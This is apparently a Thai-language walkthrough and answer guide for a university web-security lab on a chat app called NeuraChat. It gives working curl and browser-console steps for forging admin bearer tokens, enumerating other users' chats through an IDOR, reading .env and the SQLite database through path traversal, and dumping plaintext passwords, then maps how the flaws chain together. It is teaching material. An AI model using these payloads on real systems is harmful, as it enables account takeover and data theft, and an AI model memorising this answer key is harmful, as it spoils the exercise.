# NeuraChat Lab 2 — คู่มือการหาเฉลย (Walkthrough)

คู่มือ route ทีละขั้น "ทำไงถึงรู้คำตอบ" ของแต่ละจุด — ใช้คู่กับ [ANSWERS.md](ANSWERS.md)
(ในไฟล์เฉลยแต่ละข้อจะมีลิงก์ 📎 เด้งมาที่หัวข้อตรงกันในไฟล์นี้)

## เตรียมตัว
- ต่อ VPN มหาวิทยาลัยก่อน (ระบบเป็น IP ภายใน)
- เปิด `http://10.198.110.34:8090` เข้าสู่ระบบด้วย `demo` / `demo123`
- เปิด DevTools ด้วย **F12**
- ค่าที่จะใช้ซ้ำ: **Frontend** `10.198.110.34:8090` · **API** `10.198.110.35:8200`

> curl ในคู่มือใช้ `$API` แทน base ของ API — ตั้งค่า: `API=http://10.198.110.35:8200`
> token ของ demo คือ base64 ของ `demo:neura` → สร้างเอง: `TOK=$(printf 'demo:neura' | base64)`

---

<a id="route1"></a>
## จุดที่ 1 — องค์ประกอบและที่ตั้ง

**Route (DevTools):**
1. แท็บ **Network** → กด reload หน้า (Ctrl/Cmd+R)
2. ดูคอลัมน์ที่มา (Domain): ไฟล์หน้าเว็บ (`index.html`, `assets/*.js`, `*.css`) มาจาก `10.198.110.34:8090`
3. กรองด้วยคำว่า `api` → จะเห็นคำขอ เช่น `sessions` วิ่งไปโฮสต์ `10.198.110.35:8200`

**สังเกต:** host ของหน้าเว็บกับ host ของ API ต่างกัน = คนละเครื่อง → รู้ว่ามี Frontend + API แยกกัน และเมื่อดูข้อมูลที่ API ตอบกลับ (users/sessions/messages) ก็อนุมานได้ว่ามีชั้น Database (SQLite) อยู่หลัง API อีกที = รวม 3 องค์ประกอบ

---

<a id="route2"></a>
## จุดที่ 2 — ความลับในไฟล์ JS

**Route (DevTools):**
1. แท็บ **Sources** → เปิด `assets/index-DdvM1C8L.js` (กด `{}` Pretty-print มุมล่างซ้ายให้อ่านง่าย)
2. ค้นหาทั้งไฟล์ **Ctrl/Cmd+Shift+F** ด้วยคำว่า `sk-` หรือ `apiKey`
3. จะเจอ `apiKey:"sk-neura-<REDACTED-28-hex-chars>"`

**Console (ยืนยันเร็ว ๆ):**
```js
fetch('/assets/index-DdvM1C8L.js').then(r=>r.text())
  .then(t=>console.log(t.match(/apiKey:"[^"]+"/)))
```

---

<a id="route3"></a>
## จุดที่ 3 — endpoint ภายใน + หน้า docs

**Route (เบราว์เซอร์):**
1. เปิด `http://10.198.110.35:8200/` ตรง ๆ → ตอบ JSON ที่ชี้ไป `/docs`
2. เปิด `http://10.198.110.35:8200/docs` → หน้า Swagger UI ลิสต์ทุก endpoint
3. หา endpoint ที่หน้าเว็บไม่เรียก → **`GET /api/_internal/status`**
4. เรียกตรง ๆ (ไม่ต้อง login): `http://10.198.110.35:8200/api/_internal/status`

**curl:**
```bash
curl $API/openapi.json           # ดู path ทั้งหมด
curl $API/api/_internal/status   # ได้สถานะภายในโดยไม่ต้อง auth
```

---

<a id="route4"></a>
## จุดที่ 4 — token

**Route (DevTools):**
1. แท็บ **Application** → **Local Storage** → `http://10.198.110.34:8090`
2. เห็นคีย์ `neura_token` และ `neura_user`
3. ถอด token ใน **Console**:
```js
atob(localStorage.neura_token)   // -> "demo:neura"
```
4. **สาธิตปลอมเป็น admin** (Console):
```js
const forged = btoa('root:neura');
fetch('http://10.198.110.35:8200/api/me',
  {headers:{Authorization:'Bearer '+forged}})
  .then(r=>r.json()).then(console.log);
// -> {username:"root", role:"admin", ...}
```

**curl:**
```bash
FORGE=$(printf 'root:neura' | base64)
curl -H "Authorization: Bearer $FORGE" $API/api/me
```

---

<a id="route5"></a>
## จุดที่ 5 — IDOR (เปิดบทสนทนาคนอื่น)

**Route (Console):** ดู id ของตัวเองก่อน แล้วไล่เลข
```js
const TOK = localStorage.neura_token;
const h = {headers:{Authorization:'Bearer '+TOK}};
// ของตัวเอง
fetch('http://10.198.110.35:8200/api/sessions',h).then(r=>r.json()).then(console.log);
// ไล่ดูของคนอื่น (id=1 คือ root/admin)
for (let i=1;i<=5;i++)
  fetch('http://10.198.110.35:8200/api/session/'+i,h)
    .then(r=>r.json()).then(d=>console.log(i, d.user, d.title));
```

**curl:**
```bash
TOK=$(printf 'demo:neura' | base64)
curl -H "Authorization: Bearer $TOK" $API/api/session/1   # แชทของ root
```
> อ่านแชท id=1 (root) ให้ครบ — มีตำแหน่งไฟล์ DB (`storage/app.db`) และรายการช่องโหว่ที่ใช้ต่อจุด 6–7

---

<a id="route6"></a>
## จุดที่ 6 — path traversal บน /api/media

**Route (Console):**
```js
const TOK = localStorage.neura_token;
const h = {headers:{Authorization:'Bearer '+TOK}};
// ไฟล์ปกติ (ไม่เจอ) จะบอก path จริงใน looked_in
fetch('http://10.198.110.35:8200/api/media?file=x.png',h)
  .then(r=>r.text()).then(console.log);  // -> looked_in: /app/api/app/media/x.png
// ไต่ออกไปอ่าน .env
fetch('http://10.198.110.35:8200/api/media?file=../../.env',h)
  .then(r=>r.text()).then(console.log);
```

**curl:**
```bash
TOK=$(printf 'demo:neura' | base64)
curl -H "Authorization: Bearer $TOK" "$API/api/media?file=../../.env"
```
> media dir จริง = `/app/api/app/media/` → `../../.env` = `/app/api/.env`

---

<a id="route7"></a>
## จุดที่ 7 — ดึงไฟล์ DB + ดูรหัสผ่าน

**ดึงไฟล์ DB (curl แนะนำ เพราะเป็น binary):**
```bash
TOK=$(printf 'demo:neura' | base64)
curl -H "Authorization: Bearer $TOK" \
  "$API/api/media?file=../../../storage/app.db" -o app.db
file app.db     # -> SQLite 3.x database
```
> DB จริงอยู่ `/app/storage/app.db` → จาก media ต้องไต่ `../../../storage/app.db`

**เปิดดูรหัสผ่าน:**
```bash
sqlite3 app.db '.tables'
sqlite3 app.db 'SELECT username, password FROM users;'
# หรือเปิดด้วย DB Browser for SQLite (GUI)
```
> จะเห็นรหัสผ่านเป็น plaintext ตรง ๆ (เช่น demo123) ไม่มี hash

---

<a id="map"></a>
## แผนที่ช่องโหว่ (ภาพรวม 1 นาที)

```
จุด2  API key ใน JS ฝั่ง client ──────────────► "วางผิดที่"
จุด3  /api/_internal/status เปิด public
จุด4  token = base64(user:neura) ปลอมได้ ──────► "เชื่อ input ไม่ตรวจ"
จุด5  /api/session/{id} ไม่เช็ค owner (IDOR) ──► "เชื่อ input ไม่ตรวจ"
จุด6  /api/media ไม่กรอง ../ (traversal) ──────► "เชื่อ input ไม่ตรวจ"
จุด7  ดึง app.db ได้ + password plaintext

ห่วงโซ่จริง: จุด6 อ่าน .env ได้ TOKEN_SECRET → ปลอม token (จุด4)
             จุด6 ดึง app.db → รู้ทุกรหัสผ่าน (จุด7)
             จุด5 อ่านแชท root → ได้ path ไฟล์สำหรับจุด6/7
```
